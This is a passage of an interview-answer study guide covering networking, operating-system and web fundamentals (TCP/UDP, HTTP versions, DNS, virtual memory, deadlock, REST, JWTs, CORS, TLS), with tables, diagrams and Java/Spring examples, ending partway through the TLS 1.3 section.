# Networking, OS & Web -- Interview Answers

---

## NETWORKING

---

<!-- id: networking-os-web/tcp-vs-udp-beyond-reliable-vs-unreliable -->
### A1. TCP vs UDP -- beyond "reliable vs unreliable" ★★

**Direct answer:**

| Property | TCP | UDP |
|---|---|---|
| Connection | Connection-oriented (stateful) | Connectionless (stateless) |
| Reliability | Guaranteed delivery via ACKs + retransmission | No delivery guarantee |
| Ordering | Strict in-order delivery (sequence numbers) | No ordering guarantee |
| Flow control | Sliding window (receiver advertises capacity) | None |
| Congestion control | AIMD, slow start, congestion avoidance | None |
| Header size | 20-60 bytes | 8 bytes |
| Head-of-line blocking | Yes -- one lost segment blocks all behind it | No |

**Why it matters:**

TCP's reliability comes at a cost. Head-of-line (HOL) blocking means that if
segment #5 out of 10 is lost, segments 6-10 are buffered and cannot be
delivered to the application until #5 is retransmitted and received. This is
devastating for real-time applications.

**When to choose UDP even for important data:**

- **Real-time streaming** (video calls, gaming): a late packet is worse than
  a lost packet. Retransmitting a voice frame that arrives 500ms late is
  useless.
- **DNS queries**: single request-response; building a TCP connection would
  triple the latency.
- **HTTP/3 (QUIC)**: builds its own reliability *on top of* UDP, but per-stream,
  avoiding TCP's HOL blocking.
- **IoT/telemetry**: high-frequency sensor data where the latest reading
  matters, not every reading.

The key insight: UDP is not "unreliable" -- it is a minimal transport that
lets the *application* decide what reliability means.

---

<!-- id: networking-os-web/tcp-three-way-handshake -->
### A2. TCP three-way handshake ★★

**Direct answer:**

```
Client                          Server
  |                               |
  |--- SYN (seq=x) ------------->|   Step 1: "I want to connect. My ISN is x."
  |                               |
  |<-- SYN-ACK (seq=y, ack=x+1) -|   Step 2: "OK. My ISN is y. I acknowledge your x."
  |                               |
  |--- ACK (ack=y+1) ----------->|   Step 3: "I acknowledge your y. We're connected."
  |                               |
```

**What is exchanged:**

1. **SYN**: Client picks an Initial Sequence Number (ISN) `x`. Sends SYN flag
   with `seq=x`. May include MSS (Maximum Segment Size), window scale, and
   SACK options.

2. **SYN-ACK**: Server picks its own ISN `y`. Acknowledges client's ISN by
   setting `ack=x+1`. Sends its own options.

3. **ACK**: Client acknowledges server's ISN with `ack=y+1`. Can carry data
   (TCP Fast Open allows this).

**Why three steps, not two?**

Two steps would leave the server unable to confirm the client received its ISN.
Without the third ACK:

- **Half-open connections**: The server allocates resources after step 2 but
  the client may never complete the connection. This is exactly what a
  **SYN flood attack** exploits.
- **ISN synchronization fails**: Both sides must agree on each other's
  sequence numbers. Two messages can only synchronize one direction.

**Why random ISNs?**

Prevents an attacker from predicting sequence numbers and injecting packets
into an existing connection (TCP sequence prediction attack).

---

<!-- id: networking-os-web/http-1-1-vs-http-2-vs-http-3 -->
### A3. HTTP/1.1 vs HTTP/2 vs HTTP/3 ★★★

**Direct answer:**

| Feature | HTTP/1.1 | HTTP/2 | HTTP/3 |
|---|---|---|---|
| Transport | TCP | TCP | QUIC (over UDP) |
| Framing | Text-based (human-readable) | **Binary framing layer** | Binary (QUIC frames) |
| Multiplexing | No (one req/resp at a time (sequential, with keep-alive reuse)) | Yes (streams over single TCP conn) | Yes (streams over QUIC) |
| HOL blocking | Application-level + transport-level | Solved at app level, NOT at transport | Solved at both levels |
| Header compression | None | HPACK | QPACK |
| Connection setup | TCP + TLS = 2-3 RTT | TCP + TLS = 2-3 RTT | 1 RTT (0-RTT on reconnect) |
| Encrypted by default | No (optional TLS) | Effectively yes (browsers require it) | Always (TLS 1.3 built into QUIC) |

**Note on server push:** HTTP/2 introduced server push (the server could send
resources before the client asked). In practice this feature was rarely
beneficial -- it was difficult to avoid pushing resources the client already
had cached, and it complicated CDN behaviour. Chrome removed support in 2022
and other browsers followed. It is **not a feature you should rely on or
highlight in designs**. The real wins of HTTP/2 are multiplexing, binary
framing, and header compression.

**The evolution of problems solved:**

```
HTTP/1.1 problem: 6 parallel TCP connections per domain,
                  each carrying one request at a time.
                  Workarounds: domain sharding, spriting, inlining.
        |
        v
HTTP/2 solves:    Single TCP connection, multiple multiplexed streams.
                  Binary framing replaces text parsing overhead.
                  HPACK compresses repetitive headers (saves bandwidth).
        |
        v
HTTP/2 problem:   TCP still has HOL blocking at the transport layer.
                  One lost TCP segment blocks ALL streams.
        |
        v
HTTP/3 solves:    QUIC gives each stream independent loss recovery.
                  Lost packet in stream A does not block stream B.
                  0-RTT resumption for returning clients.
```

**Why HTTP/3 uses UDP, not "a new protocol":**

Deploying a new transport protocol is nearly impossible -- middleboxes (NATs,
firewalls) drop unknown protocol numbers. UDP passes through almost everywhere.
QUIC is essentially "TCP reimagined" running in userspace over UDP.

---

<!-- id: networking-os-web/dns-resolution-process -->
### A4. DNS resolution process ★★

**Direct answer -- step by step:**

```
1. Browser cache         -- check local cache first
2. OS resolver cache     -- /etc/hosts, then OS DNS cache
3. Recursive resolver    -- usually your ISP or 8.8.8.8 / 1.1.1.1
4. Root nameserver       -- "I don't know example.com, but .com is handled by X"
5. TLD nameserver (.com) -- "example.com is handled by ns1.example.com"
6. Authoritative NS      -- "example.com = 93.184.216.34" (with TTL)
7. Answer cached at each layer according to TTL
```

**Recursive vs Iterative:**

- **Recursive**: The client asks one resolver, and that resolver does all the
  work -- querying root, TLD, and authoritative servers on the client's behalf.
  Returns the final answer. This is what your laptop does: it asks one
  recursive resolver and gets the answer.

- **Iterative**: The server responds with a referral ("I don't know, but ask
  *this* server"). The querying party must follow the chain itself. Root and
  TLD servers typically respond iteratively.

```
Recursive (client's view):         Iterative (resolver's work):
  Client --> Resolver               Resolver --> Root: "who has .com?"
  Client <-- Answer                 Resolver --> TLD:  "who has example.com?"
                                    Resolver --> Auth: "what is example.com?"
                                    Resolver <-- 93.184.216.34
```

**TTL and caching:**

- Each DNS record has a TTL (Time To Live) in seconds.
- The recursive resolver caches the result for TTL seconds.
- Lower TTL = faster propagation of changes, but more DNS queries.
- Typical TTLs: 300s (5 min) for dynamic services, 86400s (1 day) for stable
  records.

---

<!-- id: networking-os-web/what-happens-when-you-type-a-url-and -->
### A5. What happens when you type a URL and press Enter ★★★

**Direct answer -- the full journey:**

**1. URL parsing**
- Browser parses the URL: scheme (`https`), host (`www.example.com`),
  port (443 implicit), path (`/page`), query string, fragment.

**2. DNS resolution**
- Browser cache -> OS cache -> recursive resolver -> root -> TLD ->
  authoritative nameserver (see A4).
- Result: IP address like `93.184.216.34`.

**3. TCP connection**
```
Client                          Server (93.184.216.34:443)
  |--- SYN ---------------------->|
  |<-- SYN-ACK -------------------|
  |--- ACK ---------------------->|  TCP established (1.5 RTT)
```

**4. TLS handshake (HTTPS)**
```
Client                          Server
  |--- ClientHello (ciphers, SNI) -->|
  |<-- ServerHello, Certificate -----|
  |--- Key exchange, Finished ------>|
  |<-- Finished ---------------------|  TLS 1.3: 1 RTT (vs TLS 1.2: 2 RTT)
```
- Client verifies server certificate against trusted CA chain.
- SNI (Server Name Indication) tells the server which certificate to use
  when multiple domains share one IP.

**5. HTTP request**
```
GET /page HTTP/1.1
Host: www.example.com
Accept: text/html
Cookie: session=abc123
```

**6. Server-side processing**
- Load balancer routes request.
- Web server (Nginx/Apache) or application server (Tomcat/Netty) handles it.
- Application logic, database queries, template rendering.
- Response generated.

**7. HTTP response**
```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Cache-Control: max-age=3600
Content-Encoding: gzip

<html>...
```

**8. Browser rendering pipeline**
```
HTML bytes -> Characters -> Tokens -> DOM tree
CSS  bytes -> Characters -> Tokens -> CSSOM tree
                                        |
DOM + CSSOM --> Render Tree --> Layout --> Paint --> Composite
```
- **DOM construction**: parse HTML, build Document Object Model.
- **CSSOM construction**: parse CSS, build CSS Object Model.
- **Render tree**: combine DOM + CSSOM (excludes `display:none` elements).
- **Layout**: calculate geometry (position, size) of each element.
- **Paint**: fill pixels (colors, text, images, borders).
- **Composite**: layer composition (GPU-accelerated for transforms/opacity).

**9. Subresource loading**
- Parser encounters `<script>`, `<link>`, `<img>` tags.
- Each may trigger new DNS + TCP + TLS + HTTP cycles.
- `<script>` blocks parsing unless `async` or `defer`.

**Caching at every layer:**
- Browser cache (HTTP `Cache-Control`, `ETag`, `Last-Modified`)
- DNS cache (TTL-based)
- CDN / reverse proxy cache
- Application-level cache (Redis, Memcached)
- Database query cache

---

## OPERATING SYSTEMS

---

<!-- id: networking-os-web/process-vs-thread-at-the-os-level -->
### A6. Process vs Thread at the OS level ★

**Direct answer:**

| Aspect | Process | Thread |
|---|---|---|
| Definition | Independent execution unit with own address space | Execution unit within a process, shares address space |
| Memory | Own virtual address space (code, data, heap, stack) | Shares code, data, heap; has own stack and registers |
| Creation cost | Expensive (copy page tables, file descriptors) | Cheap (allocate stack, register set) |
| Context switch | Expensive (flush TLB, switch page tables) | Cheaper (same address space, no TLB flush) |
| Communication | IPC: pipes, sockets, shared memory, message queues | Direct shared memory (same address space) |
| Isolation | Strong -- crash in one process does not affect others | Weak -- one thread can corrupt entire process |
| OS representation | PCB (Process Control Block) | TCB (Thread Control Block) |

**Memory layout of a process:**

```
High address
+-----------------------+
|       Stack           |  <-- per-thread (each thread gets its own)
|         |             |
|         v             |
|       (gap)           |
|         ^             |
|         |             |
|       Heap            |  <-- shared among threads (malloc, new)
+-----------------------+
|       BSS             |  <-- uninitialized global/static data
+-----------------------+
|       Data            |  <-- initialized global/static data
+-----------------------+
|       Text (Code)     |  <-- read-only, shared
+-----------------------+
Low address
```

**How Java maps to this:**

- A Java process = one OS process (the JVM).
- Java threads before JDK 21 = OS (kernel) threads, 1:1 mapping.
- Virtual threads (JDK 21+) = many-to-few mapping onto platform (OS) threads.
- Java's heap lives in the process's heap segment; each thread has its own
  OS stack.

---

<!-- id: networking-os-web/context-switching-what-actually-happens -->
### A7. Context switching -- what actually happens ★★

**Direct answer:**

A context switch is the OS saving the state of the currently running
thread/process and restoring the state of the next one to run.

**Steps for a thread context switch (same process):**

```
1. Interrupt or system call triggers switch
2. Enter kernel mode (user -> kernel transition)
3. Save current thread state to its TCB:
   - Program counter (PC)
   - Stack pointer (SP)
   - General-purpose registers (EAX, EBX, ... or x0-x30 on ARM)
   - Floating-point registers
   - Status/flag registers
4. Update current thread state to "Ready" or "Blocked"
5. Run scheduler to pick next thread
6. Restore next thread's state from its TCB
7. Return to user mode
```

**Additional steps for a process context switch:**

```
8. Switch page tables (CR3 register on x86)
9. Flush TLB (Translation Lookaside Buffer) -- or use ASID/PCID to avoid
```

Note: CPU cache pollution is a passive side effect (the new process's memory
accesses naturally displace cached lines), not an explicit OS action.

**Why it is expensive:**

| Cost | Cause |
|---|---|
| **Direct CPU cost** | ~1-10 microseconds to save/restore registers |
| **TLB flush** | After switching page tables, every memory access is a TLB miss until cache warms up |
| **Cache pollution** | New thread's working set evicts old thread's cached data (L1/L2/L3) |
| **Pipeline flush** | CPU pipeline must be drained |
| **Scheduler overhead** | Deciding which thread to run next |

The indirect costs (TLB, cache) dwarf the direct register save/restore cost.
This is why thread switches (same address space) are cheaper than process
switches -- no TLB flush needed.

**Java relevance:**
- Excessive threads (thousands of OS threads) = excessive context switches.
- Virtual threads (JDK 21) avoid OS context switches by switching in
  userspace on the carrier thread's stack.
- `-XX:+UseThreadPriorities` maps to OS scheduling priorities.

---

<!-- id: networking-os-web/virtual-memory-paging-and-page-faults -->
### A8. Virtual memory, paging, and page faults ★★★

**Direct answer:**

Virtual memory gives each process the illusion of having a large, contiguous,
private address space. The OS and hardware (MMU) translate virtual addresses
to physical addresses on the fly.

**Page table structure:**

```
Virtual Address:
+------------+------------+----------+
| Page Dir   | Page Table | Offset   |
| Index      | Index      | (12 bits)|
+------------+------------+----------+
      |             |
      v             v
  +--------+   +--------+
  | PDE    |-->| PTE    |--> Physical Frame Number
  +--------+   +--------+
                   |
                   +--> Flags: Present, R/W, User/Kernel, Dirty, Accessed
```

- **Page size**: typically 4 KB (x86); huge pages = 2 MB or 1 GB.
- **TLB**: hardware cache of recent virtual-to-physical translations.
  TLB miss = walk the page table in memory (expensive).

**Page fault types:**

| Type | Cause | Cost |
|---|---|---|
| **Minor (soft)** | Page is in memory but not mapped in page table (e.g., COW, first access to mmap'd file already in page cache) | ~microseconds |
| **Major (hard)** | Page is on disk (swapped out or never loaded); must read from disk | ~milliseconds (1000x slower) |
| **Invalid** | Access to truly unmapped address | SIGSEGV (segfault) |

**Page replacement algorithms:**

| Algorithm | Description | Used in practice? |
|---|---|---|
| **Optimal (Belady)** | Evict page used farthest in future | Theoretical only |
| **LRU** | Evict least recently used page | Approximated (expensive to implement exactly) |
| **Clock (Second Chance)** | Circular list with "accessed" bit; skip recently used pages | Yes -- Linux uses a variant |
| **LRU Approximation** | Linux uses two lists: Active and Inactive, with aging | Yes -- this is what Linux actually does |

**Thrashing:**

When the working set exceeds physical memory, the OS spends more time
swapping pages in and out than executing useful work. CPU utilization
drops despite high page fault rate.

**Java connection:**

- The JVM's heap is backed by virtual memory pages.
- GC can cause major page faults if heap pages were swapped out ("GC pause
  amplification").
- `-XX:+AlwaysPreTouch` pre-faults all heap pages at startup, converting
  major faults to minor faults at a predictable time.
- Large pages (`-XX:+UseLargePages`) reduce TLB misses for large heaps.

---

<!-- id: networking-os-web/mutex-vs-semaphore-at-the-os-level -->
### A9. Mutex vs Semaphore at the OS level ★★

**Direct answer:**

| Property | Mutex | Semaphore |
|---|---|---|
| Purpose | Mutual exclusion (protect critical section) | Resource counting / signaling |
| Values | Binary: locked or unlocked | Integer >= 0 (counting semaphore) |
| Ownership | Yes -- only the thread that locked it can unlock it | No ownership -- any thread can signal (post) |
| Recursion | Can be recursive (reentrant) | Not applicable |
| Use case | "Only one thread in this section" | "Up to N threads can access this resource" |

**Can a binary semaphore replace a mutex?**

Technically, a binary semaphore (values 0 and 1) can provide mutual exclusion.
But there are critical differences:

1. **No ownership**: Thread A can `wait()`, Thread B can `signal()`. This
   breaks the mutual exclusion contract and enables accidental misuse.
2. **No priority inheritance**: Mutexes support priority inheritance to
   prevent priority inversion. Semaphores do not.
3. **No recursive locking**: A thread that holds a mutex can lock it again
   (if reentrant). A thread that `wait()`s on a semaphore it already acquired
   will deadlock.

**Priority inversion example:**

```
Low-priority thread T_low holds mutex M.
High-priority thread T_high wants M, blocks.
Medium-priority thread T_med preempts T_low (higher priority than T_low, does not need M).

T_high is blocked on the mutex (held by T_low);
T_low is preempted by T_med (not blocked -- preempted);
so T_high waits for T_med indirectly.
--> T_high is effectively running at T_low's priority.

Solution: Priority inheritance -- temporarily boost T_low to T_high's priority
          while T_low holds the mutex T_high needs.
```

**Java mapping:**

| OS concept | Java equivalent |
|---|---|
| Mutex | `synchronized` block, `ReentrantLock` |
| Binary semaphore | `Semaphore(1)` -- but no ownership enforcement |
| Counting semaphore | `Semaphore(n)` |
| Priority inheritance | Not directly supported by JVM (OS-dependent) |

---

<!-- id: networking-os-web/deadlock-conditions-the-four-coffman -->
### A10. Deadlock conditions -- the four Coffman conditions ★★

**Direct answer:**

All four conditions must hold simultaneously for deadlock:

| # | Condition | Meaning |
|---|---|---|
| 1 | **Mutual Exclusion** | At least one resource is non-sharable (only one thread can hold it) |
| 2 | **Hold and Wait** | A thread holds one resource while waiting for another |
| 3 | **No Preemption** | Resources cannot be forcibly taken from a thread |
| 4 | **Circular Wait** | A cycle exists: T1 waits for T2's resource, T2 waits for T1's resource |

**Prevention strategies (break any one condition):**

| Condition | Prevention strategy |
|---|---|
| Mutual Exclusion | Use lock-free data structures, read-write locks (readers can share) |
| Hold and Wait | Acquire all resources atomically before starting, or release all before requesting new ones |
| No Preemption | Allow lock timeouts (`tryLock` with timeout); if you can't get it, release what you have |
| Circular Wait | **Lock ordering** -- always acquire locks in a globally consistent order |

**Java deadlock example:**

```java
// Thread 1                      // Thread 2
synchronized (lockA) {           synchronized (lockB) {
    synchronized (lockB) {           synchronized (lockA) {
        // work                          // work
    }                                }
}                                }
```

Both conditions satisfied: Thread 1 holds A, wants B. Thread 2 holds B, wants A.
Circular wait.

**Fix -- enforce lock ordering (break circular wait):**

```java
// BOTH threads acquire in the same order: A before B
// Thread 1                      // Thread 2
synchronized (lockA) {           synchronized (lockA) {
    synchronized (lockB) {           synchronized (lockB) {
        // work                          // work
    }                                }
}                                }
```

**Java-specific tools for deadlock detection:**

- `jstack <pid>` -- prints thread dump, detects deadlocks automatically.
- `ThreadMXBean.findDeadlockedThreads()` -- programmatic detection.
- `ReentrantLock.tryLock(timeout, unit)` -- breaks "hold and wait" by
  timing out.
- JConsole / VisualVM -- GUI deadlock detection.

---

## WEB

---

<!-- id: networking-os-web/rest-constraints-all-six -->
### A11. REST constraints -- all six ★★

**Direct answer:**

Roy Fielding defined six constraints in his 2000 dissertation:

| # | Constraint | Meaning |
|---|---|---|
| 1 | **Client-Server** | Separation of concerns. Client handles UI, server handles data storage. They evolve independently. |
| 2 | **Stateless** | Each request contains ALL information the server needs. No server-side session state between requests. |
| 3 | **Cacheable** | Responses must declare themselves cacheable or non-cacheable. Clients and intermediaries can cache responses. |
| 4 | **Uniform Interface** | The central distinguishing feature. Four sub-constraints: resource identification (URIs), resource manipulation through representations, self-descriptive messages, HATEOAS. |
| 5 | **Layered System** | Client cannot tell if it is connected directly to the server or through intermediaries (load balancers, CDNs, proxies). |
| 6 | **Code on Demand** (optional) | Server can extend client functionality by sending executable code (e.g., JavaScript). This is the only optional constraint. |

**The constraint most teams violate -- Stateless:**

Many "REST" APIs use server-side sessions (session IDs in cookies), making
the server stateful. Each request does NOT contain all the information needed.
True statelessness means using tokens (JWT) or passing all context in each
request.

**The constraint most teams have never heard of -- HATEOAS:**

Hypermedia As The Engine Of Application State. Responses should include
links telling the client what actions are possible:

```json
{
  "order": {
    "id": 42,
    "status": "pending",
    "_links": {
      "self":    { "href": "/orders/42" },
      "cancel":  { "href": "/orders/42/cancel", "method": "POST" },
      "payment": { "href": "/orders/42/pay", "method": "POST" }
    }
  }
}
```

Almost no public API implements HATEOAS. If your API does not, it is
"REST-ish" (or "HTTP API"), not truly RESTful. And that is fine -- most
teams don't need HATEOAS.

---

<!-- id: networking-os-web/http-methods-put-vs-patch-post-vs-put -->
### A12. HTTP methods: PUT vs PATCH, POST vs PUT ★★

**Direct answer:**

| Method | Idempotent? | Meaning |
|---|---|---|
| GET | Yes | Retrieve a resource. No side effects. |
| POST | **No** | Create a new resource (or trigger processing). Server decides URI. |
| PUT | Yes | Replace the entire resource at the given URI. Client specifies URI. |
| PATCH | **No*** | Partially update a resource. Only send changed fields. |
| DELETE | Yes | Remove a resource. |

*PATCH *can* be idempotent but is not required to be by the spec.

**Idempotency explained:**

An operation is idempotent if performing it N times produces the same result
as performing it once.

```
PUT /users/42 { "name": "Alice", "email": "alice@ex.com" }
-- Call it 10 times: user 42 is always { name: Alice, email: alice@ex.com }
-- Idempotent.

POST /users { "name": "Alice" }
-- Call it 10 times: creates 10 different users (IDs 42-51)
-- NOT idempotent.
```

**PUT vs PATCH:**

```
Current resource:  { "name": "Alice", "email": "a@ex.com", "age": 30 }

PUT  /users/42     { "name": "Alice", "email": "b@ex.com" }
Result:            { "name": "Alice", "email": "b@ex.com" }
-- age is GONE. PUT replaces the entire resource.

PATCH /users/42    { "email": "b@ex.com" }
Result:            { "name": "Alice", "email": "b@ex.com", "age": 30 }
-- Only email changed. Other fields preserved.
```

**POST vs PUT -- who decides the URI?**

```
POST /users        --> server creates /users/42 (server picks the ID)
PUT  /users/42     --> client specifies the URI explicitly
```

If the client knows the resource identifier, use PUT. If the server assigns
it, use POST.

---

<!-- id: networking-os-web/http-status-codes-401-vs-403-301-vs-302 -->
### A13. HTTP status codes -- 401 vs 403, 301 vs 302 ★★

**Direct answer:**

**401 Unauthorized vs 403 Forbidden:**

| Code | Meaning | Action for client |
|---|---|---|
| **401 Unauthorized** | "I don't know who you are." Authentication is missing or invalid. | Provide/fix credentials (e.g., `Authorization` header). Server SHOULD send `WWW-Authenticate` header. |
| **403 Forbidden** | "I know who you are, but you don't have permission." Authentication succeeded, authorization failed. | Do not retry with same credentials. Request higher privileges or different resource. |

```
No token        --> 401 (authenticate yourself)
Invalid token   --> 401 (your credentials are bad)
Valid token,
but user is not
an admin        --> 403 (you're authenticated but not authorized)
```

The name "401 Unauthorized" is a misnomer in the HTTP spec. It really means
"Unauthenticated."

**301 Moved Permanently vs 302 Found:**

| Code | Meaning | Caching | Method change |
|---|---|---|---|
| **301 Moved Permanently** | Resource has permanently moved to a new URI. | Browsers and search engines cache this permanently. | Browsers may change POST to GET (historical behavior). |
| **302 Found** | Resource is temporarily at a different URI. | NOT cached by default. | Browsers may change POST to GET (same historical bug). |
| **307 Temporary Redirect** | Like 302 but method is preserved. | NOT cached. | Method MUST NOT change. |
| **308 Permanent Redirect** | Like 301 but method is preserved. | Cached permanently. | Method MUST NOT change. |

**Practical guidance:**

- Migrating from HTTP to HTTPS permanently: **301**.
- Temporarily redirecting during maintenance: **302** (or **307** if you need
  to preserve the HTTP method).
- API redirect where POST must stay POST: **307** or **308**.
- SEO: 301 passes link equity to the new URL; 302 does not.

---

<!-- id: networking-os-web/cookies-sessions-and-jwts-how-they-relate -->
### A14. Cookies, Sessions, and JWTs -- how they relate and differ ★★★

**Direct answer:**

These three concepts operate at different layers and are often confused
because they can be combined. Understanding the layers is essential.

**Layer 1: Cookies -- a storage and transport mechanism**

A cookie is NOT an authentication approach. It is a small piece of data
(max ~4 KB) the server asks the browser to store via `Set-Cookie` and the
browser sends back automatically on subsequent requests via the `Cookie`
header. A cookie can carry *anything*: a session ID, a JWT, user preferences,
tracking data.

```
Server --> Browser:  Set-Cookie: sid=abc123; HttpOnly; Secure; SameSite=Strict; Path=/
Browser --> Server:  Cookie: sid=abc123     (on every subsequent request to that domain)
```

Key cookie attributes:
- `HttpOnly` -- not accessible to JavaScript (mitigates XSS theft)
- `Secure` -- only sent over HTTPS
- `SameSite=Strict|Lax|None` -- controls cross-site sending (mitigates CSRF)
- `Domain`, `Path` -- scope of the cookie
- `Max-Age` / `Expires` -- lifetime

**Layer 2: Sessions -- server-side state**

A session is server-side state tied to a client via an opaque identifier
(the session ID). The session ID is typically transported in a cookie, but
could also be in a URL parameter or header.

```
Browser                              Server
  |--- Cookie: sid=abc123 -------->|
  |                                | session_store.get("abc123")
  |                                | --> { user: "alice", role: "admin", cart: [...] }
  |<-- response -------------------|
```

The server holds the data (in memory, Redis, a database). The client holds
only the opaque key. This is **stateful** -- the server must look up state
on every request.

| Advantage | Disadvantage |
|---|---|
| Easy revocation (delete the entry) | Requires shared session store for horizontal scaling |
| Small payload (just the session ID) | Sticky sessions or external store (Redis) needed |
| Server controls all data | Server memory/storage grows with active users |

**Layer 3: JWTs -- self-contained stateless tokens**

A JWT (JSON Web Token) is a signed (and optionally encrypted) token that
carries claims *inside itself*. The server does not need to look up any
state -- it verifies the cryptographic signature and reads the claims.

```
Header.Payload.Signature

Header:    { "alg": "RS256", "typ": "JWT" }
Payload:   { "sub": "user123", "role": "admin", "exp": 1735000000 }
Signature: RSA-SHA256(base64url(header) + "." + base64url(payload), privateKey)
```

JWTs can be transported in cookies, in the `Authorization: Bearer <token>`
header, or in request bodies. The JWT is the *content*; the cookie or header
is the *transport*.

| Advantage | Disadvantage |
|---|---|
| Stateless -- any server can validate | Hard to revoke (valid until expiry) |
| Works across domains/services | Larger payload (~800+ bytes) |
| No shared session store needed | Revocation requires a blacklist (adds state back) |

**How they combine -- the common patterns:**

```
Pattern 1: Session ID in a cookie (traditional web apps)
  Cookie transports --> Session ID --> server looks up state
  Stateful. Easy revocation. Needs shared store for scaling.

Pattern 2: JWT in Authorization header (SPAs, mobile, microservices)
  Authorization header transports --> JWT --> server verifies signature
  Stateless. Hard to revoke. Works cross-domain.

Pattern 3: JWT in an HttpOnly cookie (best-practice hybrid)
  Cookie transports --> JWT --> server verifies signature
  Stateless validation + XSS protection from HttpOnly.
  CSRF protection via SameSite attribute.
```

**Security comparison by attack vector:**

| Attack | Session ID in cookie | JWT in localStorage + header | JWT in HttpOnly cookie |
|---|---|---|---|
| **XSS** | Protected (`HttpOnly`) | **Vulnerable** (JS can read localStorage) | Protected (`HttpOnly`) |
| **CSRF** | **Vulnerable** unless `SameSite` or CSRF token | Not vulnerable (not auto-sent) | Mitigated with `SameSite=Strict` |
| **Revocation** | Immediate (delete from store) | Must wait for expiry or maintain blacklist | Same as JWT in header |
| **Scalability** | Needs shared session store | No shared state needed | No shared state needed |

**When to choose each approach:**

- **Session ID in cookie**: Server-rendered web apps (Spring MVC + Thymeleaf),
  need instant revocation, single-domain. This is what `HttpSession` in
  Servlet containers gives you out of the box.
- **JWT in header**: Microservice-to-microservice auth, mobile API clients,
  cross-domain scenarios. Use short-lived access tokens + longer-lived
  refresh tokens.
- **JWT in HttpOnly cookie**: SPAs that need stateless validation with
  strong XSS/CSRF protection. Combines the best properties of both.

**Spring Boot example (session-based):**

```java
// Spring Session with Redis -- transparent session sharing across instances
@EnableRedisHttpSession
@Configuration
public class SessionConfig {
    // HttpSession backed by Redis, session ID in JSESSIONID cookie
}
```

**Spring Boot example (JWT-based):**

```java
// Spring Security with JWT filter
@Component
public class JwtAuthFilter extends OncePerRequestFilter {
    @Override
    protected void doFilterInternal(HttpServletRequest req,
            HttpServletResponse resp, FilterChain chain) throws ... {
        String token = extractToken(req);  // from cookie or Authorization header
        if (token != null && jwtValidator.isValid(token)) {
            Claims claims = jwtValidator.parse(token);
            SecurityContextHolder.getContext()
                .setAuthentication(toAuthentication(claims));
        }
        chain.doFilter(req, resp);
    }
}
```

---

<!-- id: networking-os-web/cors-what-problem-does-it-solve-and-how -->
### A15. CORS -- what problem does it solve and how ★★

**Direct answer:**

**Same-Origin Policy (SOP):**

Browsers restrict scripts on page A from reading responses from a different
origin B. An "origin" is the tuple: `(scheme, host, port)`.

```
https://app.example.com:443  -- this is one origin
https://api.example.com:443  -- different origin (different host)
http://app.example.com:443   -- different origin (different scheme)
https://app.example.com:8080 -- different origin (different port)
```

SOP exists to prevent malicious sites from reading your data from other
sites where you are authenticated. Without SOP, `evil.com` could make
requests to `bank.com` using your cookies and read the response.

**What CORS does:**

CORS (Cross-Origin Resource Sharing) is a controlled relaxation of SOP.
The *server* tells the browser: "It's OK for these origins to read my
responses."

**Simple requests** (GET, POST with simple headers) go directly:

```
Browser --> Server
GET /api/data
Origin: https://app.example.com

Server --> Browser
Access-Control-Allow-Origin: https://app.example.com
```

**Preflight requests** (PUT, DELETE, custom headers, non-simple content types):

```
Step 1: Preflight
Browser --> Server
OPTIONS /api/data
Origin: https://app.example.com
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: Authorization, Content-Type

Server --> Browser
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET, PUT, DELETE
Access-Control-Allow-Headers: Authorization, Content-Type
Access-Control-Max-Age: 86400          <-- cache preflight for 24h

Step 2: Actual request (only if preflight succeeds)
Browser --> Server
PUT /api/data
Origin: https://app.example.com
Authorization: Bearer token123
Content-Type: application/json
```

**Key headers:**

| Header | Direction | Purpose |
|---|---|---|
| `Origin` | Request | Browser tells server where the request came from |
| `Access-Control-Allow-Origin` | Response | Server says which origins are allowed (`*` or specific) |
| `Access-Control-Allow-Methods` | Response | Allowed HTTP methods |
| `Access-Control-Allow-Headers` | Response | Allowed custom headers |
| `Access-Control-Allow-Credentials` | Response | Whether cookies/auth headers are allowed (cannot use with `*` origin) |
| `Access-Control-Max-Age` | Response | How long to cache preflight response |

**Why CORS is a browser-only concern:**

CORS is enforced by the **browser**, not the server. The server always
processes the request and sends a response. The browser decides whether to
let JavaScript read the response based on the CORS headers.

This means:
- `curl`, Postman, and server-to-server calls are **never** affected by CORS.
- CORS is NOT a security boundary on the server. It does not prevent requests
  from being processed.
- If you need to block unauthorized requests, use authentication and
  authorization on the server.

**Common mistake:**

Setting `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true`
is **invalid** and browsers will reject it. When credentials (cookies) are
involved, the server must specify the exact origin.

**Spring Boot example:**

```java
@Configuration
public class CorsConfig implements WebMvcConfigurer {
    @Override
    public void addCorsMappings(CorsRegistry registry) {
        registry.addMapping("/api/**")
                .allowedOrigins("https://app.example.com")
                .allowedMethods("GET", "POST", "PUT", "DELETE")
                .allowedHeaders("Authorization", "Content-Type")
                .allowCredentials(true)
                .maxAge(3600);
    }
}
```

---

<!-- id: networking-os-web/tls-ssl-handshake-step-by-step -->
### A16. TLS/SSL handshake -- step by step ★★★

**Direct answer:**

TLS (Transport Layer Security) encrypts data in transit. SSL is the
deprecated predecessor -- when people say "SSL" today they almost always
mean TLS.

Note: TLS 1.0 and 1.1 were formally deprecated by RFC 8996 (2021). Modern
systems should use TLS 1.2 minimum, preferably TLS 1.3.

**TLS 1.2 handshake (2 round-trips):**

```
Client                                  Server
  |                                       |
  |--- ClientHello ---------------------->|  Supported cipher suites,
  |    (TLS version, ciphers, random)     |  client random, SNI
  |                                       |
  |<-- ServerHello -----------------------|  Chosen cipher suite,
  |    Certificate                        |  server random,
  |    ServerKeyExchange (if needed)      |  server certificate
  |    ServerHelloDone                    |  
  |                                       |  RTT 1
  |--- ClientKeyExchange --------------->|  Premaster secret
  |    ChangeCipherSpec                   |  (encrypted with server's
  |    Finished (encrypted)               |  public key)
  |                                       |
  |<-- ChangeCipherSpec ------------------|
  |    Finished (encrypted)               |  RTT 2
  |                                       |
  |=== Application Data (encrypted) =====|
```

**TLS 1.3 handshake (1 round-trip):**

```
Client                                  Server
  |                                       |
  |--- ClientHello ---------------------->|  Supported ciphers, key shares
  |    + key_share                        |  (client guesses which key
  |    + supported_versions               |  exchange the server will pick
  |                                       |  and sends its share upfront)
  |                                       |
  |<-- ServerHello -----------------------|  Chosen cipher, server key share
  |    + key_share                        |  
  |    {EncryptedExtensions}              |  Everything after ServerHello
